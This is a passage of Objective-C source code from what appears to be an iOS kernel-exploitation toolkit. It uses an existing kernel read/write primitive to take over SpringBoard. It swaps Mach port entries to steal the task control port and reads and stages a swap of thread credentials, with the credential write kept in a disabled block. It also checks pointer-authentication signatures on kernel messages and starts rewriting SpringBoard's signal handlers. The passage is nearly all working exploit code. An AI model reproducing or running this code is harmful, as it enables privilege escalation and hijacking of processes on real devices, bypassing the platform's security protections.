                @"task entry bridge queue allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), queue, queue,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(201,
            [NSString stringWithFormat:
                @"task entry bridge queue send right failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                            &donor);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(202,
            [NSString stringWithFormat:
                @"task entry bridge donor allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), donor, donor,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(203,
            [NSString stringWithFormat:
                @"task entry bridge donor send right failed: 0x%x", kr]);
        goto cleanup;
    }

    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"task entry bridge target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(204,
            @"task entry bridge target was not SpringBoard");
        goto cleanup;
    }
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    if (!RCReadPortEntry(selfTask, mach_task_self(), &selfEntry,
                         &rawSelfEntryPort, &operationError) ||
        !RCReadPortEntry(selfTask, donor, &donorEntry, &rawDonorPort,
                         &operationError) ||
        !RCRead64(selfTask + 0xc0, &rawSelfControl, &operationError,
                  @"task entry bridge self cached control port") ||
        !RCRead64(targetTask + 0xc0, &rawTargetControl, &operationError,
                  @"task entry bridge target cached control port")) {
        goto cleanup;
    }
    targetControl = RCPointerForAccess(rawTargetControl);
    if (!RCIsKernelPointer(targetControl) ||
        !RCRead64(targetControl, &targetControlWord, &operationError,
                  @"task entry bridge target control word") ||
        !RCRead64(targetControl + o->ipc_port_kobject,
                  &rawTargetKobject, &operationError,
                  @"task entry bridge target control kobject")) {
        goto cleanup;
    }
    BOOL rawStorageCompatible = rawSelfControl == rawSelfEntryPort;
    uint64_t targetKobject = RCPointerForAccess(rawTargetKobject);
    RCLog(logger,
        @"RC DUO TASK_ENTRY_BRIDGE phase=preflight self_entry=0x%016llx self_control_raw=0x%016llx self_entry_raw=0x%016llx donor_entry=0x%016llx donor_raw=0x%016llx target_control_raw=0x%016llx target_control=0x%016llx target_type=%u target_kobject=0x%016llx raw_storage_compatible=%d",
        selfEntry, rawSelfControl, rawSelfEntryPort, donorEntry,
        rawDonorPort, rawTargetControl, targetControl,
        (unsigned)(uint8_t)targetControlWord, targetKobject,
        rawStorageCompatible);
    if (!rawStorageCompatible || rawTargetControl == rawDonorPort ||
        (uint8_t)targetControlWord != 17 || targetKobject != targetTask) {
        operationError = RCError(205,
            @"task entry bridge pointer encoding or target control validation failed");
        goto cleanup;
    }
    if (krw_kread_bulk_session_end() != KRWStatusOK) {
        operationError = RCError(KRWStatusPrimitiveFailed,
            @"task entry bridge bulk read end failed");
        goto cleanup;
    }
    bulkOpen = NO;

    if (!RCWrite64(donorEntry + o->ipc_entry_object, rawTargetControl,
                   &operationError,
                   @"task entry bridge donor install")) {
        goto cleanup;
    }
    entrySwapped = YES;
    if (!RCQuiesceTransport(30000, logger, &operationError,
                            @"task-entry-bridge-installed")) {
        goto cleanup;
    }

    RCDuoKmsgPortProbeMessage message = {0};
    message.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) |
        MACH_MSGH_BITS_COMPLEX;
    message.head.msgh_size = sizeof(message);
    message.head.msgh_remote_port = queue;
    message.head.msgh_id = 0x47525659;
    message.body.msgh_descriptor_count = 1;
    message.port.name = donor;
    message.port.disposition = MACH_MSG_TYPE_COPY_SEND;
    message.port.type = MACH_MSG_PORT_DESCRIPTOR;
    message.cookie = UINT64_C(0x5441534b42524944);
    sendKR = mach_msg(&message.head, MACH_SEND_MSG, sizeof(message), 0,
                      MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                      MACH_PORT_NULL);
    if (sendKR != KERN_SUCCESS) {
        operationError = RCError(206,
            [NSString stringWithFormat:
                @"task entry bridge message send failed: 0x%x", sendKR]);
        goto cleanup;
    }
    queued = YES;

    if (!RCWrite64(donorEntry + o->ipc_entry_object, rawDonorPort,
                   &operationError,
                   @"task entry bridge donor restore") ||
        !RCQuiesceTransport(30000, logger, &operationError,
                            @"task-entry-bridge-restored")) {
        goto cleanup;
    }
    entrySwapped = NO;

    RCDuoKmsgPortProbeMessage received = {0};
    receiveKR = mach_msg(&received.head,
        MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(received), queue,
        5000, MACH_PORT_NULL);
    if (receiveKR != KERN_SUCCESS ||
        received.body.msgh_descriptor_count != 1 ||
        received.port.type != MACH_MSG_PORT_DESCRIPTOR ||
        !MACH_PORT_VALID(received.port.name) ||
        received.port.name == donor) {
        operationError = RCError(207,
            [NSString stringWithFormat:
                @"task entry bridge receive failed: 0x%x", receiveKR]);
        goto cleanup;
    }
    queued = NO;
    acquired = received.port.name;
    received.port.name = MACH_PORT_NULL;
    if (!RCValidateSpringBoardTaskPort(acquired, targetPID, YES, logger,
                                       &operationError)) goto cleanup;

    passed = YES;
    if (taskPort) {
        *taskPort = acquired;
        acquired = MACH_PORT_NULL;
    }

cleanup:
    if (entrySwapped) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(
            donorEntry + o->ipc_entry_object, rawDonorPort,
            &restoreError, @"task entry bridge emergency donor restore") &&
            RCQuiesceTransport(30000, logger, &restoreError,
                               @"task-entry-bridge-emergency-restore");
        entrySwapped = !restored;
        if (!restored && !operationError) operationError = restoreError;
    }
    if (bulkOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"task entry bridge bulk cleanup failed");
    }
    if (MACH_PORT_VALID(acquired))
        mach_port_deallocate(mach_task_self(), acquired);
    if (!entrySwapped && MACH_PORT_VALID(donor)) RCDestroyPort(donor);
    if (MACH_PORT_VALID(queue)) RCDestroyPort(queue);
    double elapsedMs = (CFAbsoluteTimeGetCurrent() - started) * 1000.0;
    RCLog(logger,
        @"RC DUO TASK_ENTRY_BRIDGE pid=%d send=0x%x receive=0x%x port=0x%x donor_restored=%d queued=%d kernel_writes=%u elapsed_ms=%.3f result=%@",
        targetPID, sendKR, receiveKR,
        taskPort ? *taskPort : MACH_PORT_NULL, !entrySwapped, queued,
        entrySwapped ? 1U : (sendKR == KERN_SUCCESS ? 2U : 0U),
        elapsedMs, passed ? @"PASS" : @"FAIL");
    if (!passed && error) *error = operationError ?: RCError(208,
        @"task entry bridge failed");
    return passed && !entrySwapped;
}

BOOL krw_duo_task_for_pid_policy_probe(mach_port_t *taskPort,
                                        krw_log_block_t logger,
                                        NSError **error) {
    if (taskPort) *taskPort = MACH_PORT_NULL;
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(187,
            @"direct task-port acquisition requires exact Duo KRW");
        return NO;
    }
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }
    pid_t credentialPID = -1;
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger credentialIndex =
        [arguments indexOfObject:@"--rc-credential-pid"];
    if (credentialIndex != NSNotFound &&
        credentialIndex + 1 < arguments.count) {
        credentialPID = (pid_t)arguments[credentialIndex + 1].intValue;
    }
    if (credentialPID <= 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-credential-pid argument");
        return NO;
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    mach_port_t acquired = MACH_PORT_NULL;
    mach_port_t selfMach = MACH_PORT_NULL;
    BOOL bulkOpen = NO, credentialInstalled = NO;
    BOOL portUpgraded = NO, passed = NO;
    uint64_t selfProc = 0, targetProc = 0, credentialProc = 0;
    uint64_t selfTask = 0, targetTask = 0, credentialTask = 0;
    uint64_t currentThread = 0, targetThread = 0, credentialThread = 0;
    uint64_t currentTRO = 0, targetTRO = 0, credentialTRO = 0;
    uint64_t currentTROOwner = 0, targetTROOwner = 0;
    uint64_t credentialTROOwner = 0;
    uint64_t currentTROProc = 0, targetTROProc = 0;
    uint64_t credentialTROProc = 0;
    uint64_t originalCredential = 0, sourceCredential = 0;
    uint64_t targetCredential = 0;
    uint32_t sourceIdentityA = 0, sourceIdentityB = 0;
    uint32_t targetIdentityA = 0, targetIdentityB = 0;
    uint64_t credentialSlotAddress = 0;
    uint64_t upgradedWordAddress = 0, originalPortWord = 0;
    kern_return_t controlKR = KERN_FAILURE;
    kern_return_t nameKR = KERN_FAILURE;
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"credential bridge bulk read begin failed");
        goto cleanup;
    }
    bulkOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError) ||
        !RCResolveProcByPID(credentialPID, info.kernelSlide,
                            &credentialProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    char credentialName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"credential bridge target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCRead(credentialProc + o->proc_name, credentialName,
                sizeof(credentialName) - 1, &operationError,
                @"credential bridge source name")) {
        if (!operationError) operationError = RCError(188,
            @"credential bridge target validation failed");
        goto cleanup;
    }
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    credentialTask = credentialProc + o->proc_task;
    selfMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfMach) ||
        !RCResolvePortKobject(selfTask, selfMach, &currentThread,
                              &operationError) ||
        !RCReadPointer(targetTask + o->task_threads, &targetThread,
                       &operationError,
                       @"credential bridge target first thread") ||
        !RCReadPointer(credentialTask + o->task_threads,
                       &credentialThread, &operationError,
                       @"credential bridge source first thread") ||
        !RCReadPointer(currentThread + o->thread_t_tro, &currentTRO,
                       &operationError,
                       @"credential bridge caller thread_ro") ||
        !RCReadPointer(targetThread + o->thread_t_tro, &targetTRO,
                       &operationError,
                       @"credential bridge target thread_ro") ||
        !RCReadPointer(credentialThread + o->thread_t_tro,
                       &credentialTRO, &operationError,
                       @"credential bridge source thread_ro") ||
        !RCRead64(currentTRO + o->thread_ro_owner, &currentTROOwner,
                  &operationError,
                  @"credential bridge caller thread_ro owner") ||
        !RCRead64(targetTRO + o->thread_ro_owner, &targetTROOwner,
                  &operationError,
                  @"credential bridge target thread_ro owner") ||
        !RCRead64(credentialTRO + o->thread_ro_owner,
                  &credentialTROOwner,
                  &operationError,
                  @"credential bridge source thread_ro owner") ||
        !RCRead64(currentTRO + 0x18, &currentTROProc,
                  &operationError,
                  @"credential bridge caller thread_ro proc") ||
        !RCRead64(targetTRO + 0x18, &targetTROProc,
                  &operationError,
                  @"credential bridge target thread_ro proc") ||
        !RCRead64(credentialTRO + 0x18, &credentialTROProc,
                  &operationError,
                  @"credential bridge source thread_ro proc") ||
        !RCRead64(currentTRO + 8, &originalCredential,
                  &operationError,
                  @"credential bridge caller thread_ro credential") ||
        !RCRead64(targetTRO + 8, &targetCredential,
                  &operationError,
                  @"credential bridge target thread_ro credential") ||
        !RCRead64(credentialTRO + 8,
                  &sourceCredential, &operationError,
                  @"credential bridge source thread_ro credential") ||
        !RCRead32(RCPointerForAccess(sourceCredential) + 0x18,
                  &sourceIdentityA, &operationError,
                  @"credential bridge source identity A") ||
        !RCRead32(RCPointerForAccess(sourceCredential) + 0x1c,
                  &sourceIdentityB, &operationError,
                  @"credential bridge source identity B") ||
        !RCRead32(RCPointerForAccess(targetCredential) + 0x18,
                  &targetIdentityA, &operationError,
                  @"credential bridge target identity A") ||
        !RCRead32(RCPointerForAccess(targetCredential) + 0x1c,
                  &targetIdentityB, &operationError,
                  @"credential bridge target identity B")) {
        goto cleanup;
    }
    credentialSlotAddress = currentTRO + 8;
    if (!RCIsKernelPointer(RCPointerForAccess(originalCredential)) ||
        !RCIsKernelPointer(RCPointerForAccess(sourceCredential)) ||
        !RCIsKernelPointer(RCPointerForAccess(targetCredential)) ||
        originalCredential == sourceCredential ||
        RCPointerForAccess(currentTROOwner) != currentThread ||
        RCPointerForAccess(targetTROOwner) != targetThread ||
        RCPointerForAccess(credentialTROOwner) != credentialThread ||
        RCPointerForAccess(currentTROProc) != selfProc ||
        RCPointerForAccess(targetTROProc) != targetProc ||
        RCPointerForAccess(credentialTROProc) != credentialProc ||
        (sourceIdentityA != 0 &&
         (sourceIdentityA != targetIdentityA ||
          sourceIdentityB != targetIdentityB))) {
        operationError = RCError(188,
            @"credential bridge thread_ro validation failed");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TASK_THREAD_RO_CRED_BRIDGE phase=preflight caller_thread=0x%016llx caller_thread_ro=0x%016llx source_thread=0x%016llx source_thread_ro=0x%016llx credential_slot=0x%016llx original_cred=0x%016llx source_cred=0x%016llx target_cred=0x%016llx source_identity=%u:%u target_identity=%u:%u route=observed-bulk",
        currentThread, currentTRO, credentialThread, credentialTRO,
        credentialSlotAddress, originalCredential, sourceCredential,
        targetCredential, sourceIdentityA, sourceIdentityB,
        targetIdentityA, targetIdentityB);
    operationError = RCError(189,
        @"thread_ro credential writes are retired on 24A94425");
    RCLog(logger,
        @"RC DUO TASK_THREAD_RO_CRED_BRIDGE phase=retired reason=read-only-zone writes=0");
    goto cleanup;
#if 0
    /* A live preflight reached this write, but SPTM rejected mutation of the
     * thread_ro allocation and the ANE transport host panicked.  Keep the
     * abandoned mutation sequence out of the binary. */
    if (!RCWrite64(credentialSlotAddress, sourceCredential, &operationError,
                   @"credential bridge thread_ro credential install")) {
        goto cleanup;
    }
    credentialInstalled = YES;
    controlKR = task_for_pid(mach_task_self(), targetPID, &acquired);
    if (controlKR != KERN_SUCCESS || !MACH_PORT_VALID(acquired)) {
        acquired = MACH_PORT_NULL;
        nameKR = task_name_for_pid(mach_task_self(), targetPID, &acquired);
    }
    if (!RCWrite64(credentialSlotAddress, originalCredential,
                   &operationError,
                   @"credential bridge thread_ro credential restore")) {
        goto cleanup;
    }
    credentialInstalled = NO;
    if (krw_kread_bulk_session_end() != KRWStatusOK) {
        operationError = RCError(KRWStatusPrimitiveFailed,
            @"credential bridge bulk read end failed");
        goto cleanup;
    }
    bulkOpen = NO;

    if (!MACH_PORT_VALID(acquired) ||
        (controlKR != KERN_SUCCESS && nameKR != KERN_SUCCESS)) {
        operationError = RCError(190, [NSString stringWithFormat:
            @"credential bridge task_for_pid=0x%x task_name_for_pid=0x%x",
            controlKR, nameKR]);
        goto cleanup;
    }
    if (controlKR != KERN_SUCCESS) {
        if (!RCUpgradeTaskPortToControl(
                selfTask, targetTask, acquired, &upgradedWordAddress,
                &originalPortWord, &portUpgraded, logger,
                &operationError)) goto cleanup;
    }
    if (!RCValidateSpringBoardTaskPort(acquired, targetPID, YES, logger,
                                       &operationError)) goto cleanup;
    passed = YES;
    portUpgraded = NO;
    if (taskPort) {
        *taskPort = acquired;
        acquired = MACH_PORT_NULL;
    }
#endif

cleanup:
    if (credentialInstalled) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(credentialSlotAddress, originalCredential,
                                  &restoreError,
                                  @"credential bridge emergency thread_ro credential restore");
        credentialInstalled = !restored;
        if (!restored && !operationError) operationError = restoreError;
    }
    if (bulkOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"credential bridge bulk cleanup failed");
    }
    if (portUpgraded && upgradedWordAddress) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(upgradedWordAddress, originalPortWord,
                                  &restoreError,
                                  @"credential bridge port rollback") &&
            RCQuiesceTransport(30000, logger, &restoreError,
                               @"credential-bridge-port-rollback");
        if (!restored && !operationError) operationError = restoreError;
    }
    if (MACH_PORT_VALID(acquired))
        mach_port_deallocate(mach_task_self(), acquired);
    if (MACH_PORT_VALID(selfMach))
        mach_port_deallocate(mach_task_self(), selfMach);
    double elapsedMs = (CFAbsoluteTimeGetCurrent() - started) * 1000.0;
    RCLog(logger,
        @"RC DUO TASK_THREAD_RO_CRED_BRIDGE pid=%d source_pid=%d caller_proc=0x%016llx target_proc=0x%016llx source_proc=0x%016llx caller_task=0x%016llx target_task=0x%016llx caller_thread=0x%016llx target_thread=0x%016llx source_thread=0x%016llx caller_thread_ro=0x%016llx target_thread_ro=0x%016llx source_thread_ro=0x%016llx credential_slot=0x%016llx original_cred=0x%016llx source_cred=0x%016llx target_cred=0x%016llx source_identity=%u:%u target_identity=%u:%u task_for_pid=0x%x task_name_for_pid=0x%x port=0x%x credential_restored=%d kernel_writes=%u elapsed_ms=%.3f result=%@",
        targetPID, credentialPID, selfProc, targetProc, credentialProc,
        selfTask, targetTask, currentThread, targetThread, credentialThread,
        currentTRO, targetTRO, credentialTRO, credentialSlotAddress,
        originalCredential, sourceCredential,
        targetCredential, sourceIdentityA, sourceIdentityB,
        targetIdentityA, targetIdentityB, controlKR, nameKR,
        taskPort ? *taskPort : MACH_PORT_NULL, !credentialInstalled,
        credentialInstalled ? 1U : (passed ?
            (controlKR == KERN_SUCCESS ? 2U : 3U) : 0U), elapsedMs,
        passed ? @"PASS" : @"FAIL");
    if (!passed && error) *error = operationError ?: RCError(190,
        @"direct credential task-port acquisition failed");
    return passed && !credentialInstalled;
}

BOOL krw_duo_kmsg_port_bridge_probe(krw_log_block_t logger,
                                     NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(191,
            @"kmsg port bridge probe requires exact Duo KRW");
        return NO;
    }

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }

    mach_port_t queue = MACH_PORT_NULL;
    mach_port_t donor = MACH_PORT_NULL;
    BOOL queued = NO;
    BOOL bulkOpen = NO;
    NSError *operationError = nil;
    BOOL passed = NO;
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            [NSString stringWithFormat:@"bulk read begin failed: %@",
                krw_last_error()]);
        goto cleanup;
    }
    bulkOpen = YES;

    kern_return_t kr = mach_port_allocate(mach_task_self(),
        MACH_PORT_RIGHT_RECEIVE, &queue);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(192,
            [NSString stringWithFormat:@"queue allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), queue, queue,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(193,
            [NSString stringWithFormat:@"queue send right failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                            &donor);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(194,
            [NSString stringWithFormat:@"donor allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), donor, donor,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(195,
            [NSString stringWithFormat:@"donor send right failed: 0x%x", kr]);
        goto cleanup;
    }

    RCDuoKmsgPortProbeMessage message = {0};
    message.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) |
        MACH_MSGH_BITS_COMPLEX;
    message.head.msgh_size = sizeof(message);
    message.head.msgh_remote_port = queue;
    message.head.msgh_id = 0x47525659;
    message.body.msgh_descriptor_count = 1;
    message.port.name = donor;
    message.port.disposition = MACH_MSG_TYPE_COPY_SEND;
    message.port.type = MACH_MSG_PORT_DESCRIPTOR;
    message.cookie = UINT64_C(0x4b4d534750524f42);
    kr = mach_msg(&message.head, MACH_SEND_MSG, sizeof(message), 0,
                  MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(196,
            [NSString stringWithFormat:@"probe message send failed: 0x%x", kr]);
        goto cleanup;
    }
    queued = YES;

    RCLog(logger,
        @"RC DUO KMSG_BRIDGE phase=read-layout queue=0x%x donor=0x%x",
        queue, donor);

    KRWInfo info = krw_info();
    const KRWDuoRemoteCallOffsets *o =
        &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t queueEntry = 0, donorEntry = 0;
    uint64_t rawQueuePort = 0, rawDonorPort = 0;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"kmsg target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"kmsg bridge target was not SpringBoard");
        goto cleanup;
    }
    uint64_t selfTask = selfProc + o->proc_task;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!RCReadPortEntry(selfTask, queue, &queueEntry, &rawQueuePort,
                         &operationError) ||
        !RCReadPortEntry(selfTask, donor, &donorEntry, &rawDonorPort,
                         &operationError)) {
        goto cleanup;
    }
    uint64_t queuePort = RCPointerForAccess(rawQueuePort);
    uint64_t donorPort = RCPointerForAccess(rawDonorPort);
    uint64_t rawKmsg = 0;
    if (!RCRead64(queuePort + 0x28, &rawKmsg, &operationError,
                  @"ipc_port message head")) {
        goto cleanup;
    }
    uint64_t kmsg = RCPointerForAccess(rawKmsg);
    if (!RCIsKernelPointer(kmsg) || (kmsg & 7)) {
        operationError = RCError(197,
            [NSString stringWithFormat:
                @"invalid queued kmsg pointer 0x%016llx", rawKmsg]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO KMSG_BRIDGE phase=descriptor-read raw_kmsg=0x%016llx kmsg=0x%016llx slot=0x%016llx",
        rawKmsg, kmsg, kmsg + 0x64);
    uint64_t descriptorRaw = 0;
    if (!RCRead64(kmsg + 0x64, &descriptorRaw, &operationError,
                  @"queued kmsg port descriptor")) {
        goto cleanup;
    }
    unsigned descriptorMatches =
        RCPointerForAccess(descriptorRaw) == donorPort ? 1 : 0;
    size_t descriptorOffset = 0x64;

    uint64_t rawTargetControl = 0;
    uint64_t targetControlWord = 0;
    uint64_t rawTargetKobject = 0;
    if (!RCRead64(targetTask + 0xc0, &rawTargetControl, &operationError,
                  @"target cached control port") ||
        !RCIsKernelPointer(RCPointerForAccess(rawTargetControl))) {
        if (!operationError) operationError = RCError(198,
            @"target cached control port was absent");
        goto cleanup;
    }
    uint64_t targetControl = RCPointerForAccess(rawTargetControl);
    if (!RCRead64(targetControl, &targetControlWord, &operationError,
                  @"target control port word") ||
        !RCRead64(targetControl + o->ipc_port_kobject,
                  &rawTargetKobject, &operationError,
                  @"target control port kobject")) {
        goto cleanup;
    }
    uint64_t targetKobject = RCPointerForAccess(rawTargetKobject);
    uint64_t descriptorSlot = kmsg + 0x64;
    uint64_t descriptorModifier =
        (descriptorSlot & UINT64_C(0x0000ffffffffffff)) |
        UINT64_C(0x01ab000000000000);
    uint64_t strippedDescriptor = RCLocalXPACD(descriptorRaw);
    uint64_t signedDonor = RCLocalPACDA(donorPort, descriptorModifier);
    uint64_t signedStripped = RCLocalPACDA(strippedDescriptor,
                                           descriptorModifier);
    BOOL localPACMatches = signedDonor == descriptorRaw ||
        signedStripped == descriptorRaw;
    passed = descriptorMatches == 1 && localPACMatches &&
        (uint8_t)targetControlWord == 17 && targetKobject == targetTask;
    RCLog(logger,
        @"RC DUO KMSG_BRIDGE layout queue_entry=0x%016llx queue_port=0x%016llx kmsg=0x%016llx donor_entry=0x%016llx donor_port=0x%016llx descriptor_matches=%u descriptor_offset=0x%zx descriptor_raw=0x%016llx descriptor_modifier=0x%016llx descriptor_xpacd=0x%016llx signed_donor=0x%016llx signed_xpacd=0x%016llx local_pac_match=%d target_task=0x%016llx target_control=0x%016llx target_type=%u target_kobject=0x%016llx kernel_writes=0 elapsed_ms=%.3f result=%@",
        queueEntry, queuePort, kmsg, donorEntry, donorPort,
        descriptorMatches, descriptorOffset, descriptorRaw,
        descriptorModifier, strippedDescriptor, signedDonor,
        signedStripped, localPACMatches, targetTask, targetControl,
        (unsigned)(uint8_t)targetControlWord, targetKobject,
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        passed ? @"PASS" : @"FAIL");
    if (!passed) operationError = RCError(199,
        @"kmsg descriptor signature did not match local PACDA or target control port validation failed");

cleanup:
    if (bulkOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"kmsg bridge bulk read cleanup failed");
            passed = NO;
        }
    }
    if (queued && MACH_PORT_VALID(queue)) {
        RCDuoKmsgPortProbeMessage received = {0};
        mach_msg(&received.head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                 sizeof(received), queue, 1000, MACH_PORT_NULL);
    }
    if (MACH_PORT_VALID(donor))
        mach_port_destroy(mach_task_self(), donor);
    if (MACH_PORT_VALID(queue))
        mach_port_destroy(mach_task_self(), queue);
    if (!passed && error) *error = operationError ?: RCError(199,
        @"kmsg port bridge read-only probe failed");
    return passed;
}

BOOL krw_duo_signal_direct_pause_probe(krw_log_block_t logger,
                                        NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(167,
            @"direct signal pause requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 5,
    };
    const int parkSignal = SIGUSR2;
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, deliveryIssued = NO, retained = NO;
    unsigned parkedCount = 0;
    uint64_t targetProc = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"direct signal pause bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    if (!RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"direct signal pause target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"direct signal pause target was not SpringBoard");
        goto cleanup;
    }

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    intptr_t pauseSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t pausePC = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!pausePC || !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        pauseSlide < 0 || (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"direct signal pause target slide")) {
        if (!operationError) operationError = RCError(168,
            @"direct signal pause address resolution failed");
        goto cleanup;
    }
    uint64_t targetPausePC = pausePC - (uint64_t)pauseSlide + targetSlide;
    if (!targetPausePC || targetPausePC > kDuoUserVAMask) {
        operationError = RCError(168,
            @"direct signal pause translated address was invalid");
        goto cleanup;
    }

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalCatchMaskOffset +
        (parkSignal & ~1) * sizeof(uint32_t);
    fieldAddress[3] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[4] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"direct signal pause field %u", index])) {
            goto cleanup;
        }
    }
    if (originalField[0] || originalField[1] ||
        ((uint32_t)originalField[4] & parkBit) != 0) {
        operationError = RCError(169,
            @"SpringBoard SIGUSR2 action was already occupied");
        goto cleanup;
    }
    /* The handler value only keeps the disposition in the caught state.
     * The kernel enters ps_trampact directly, so this path performs no
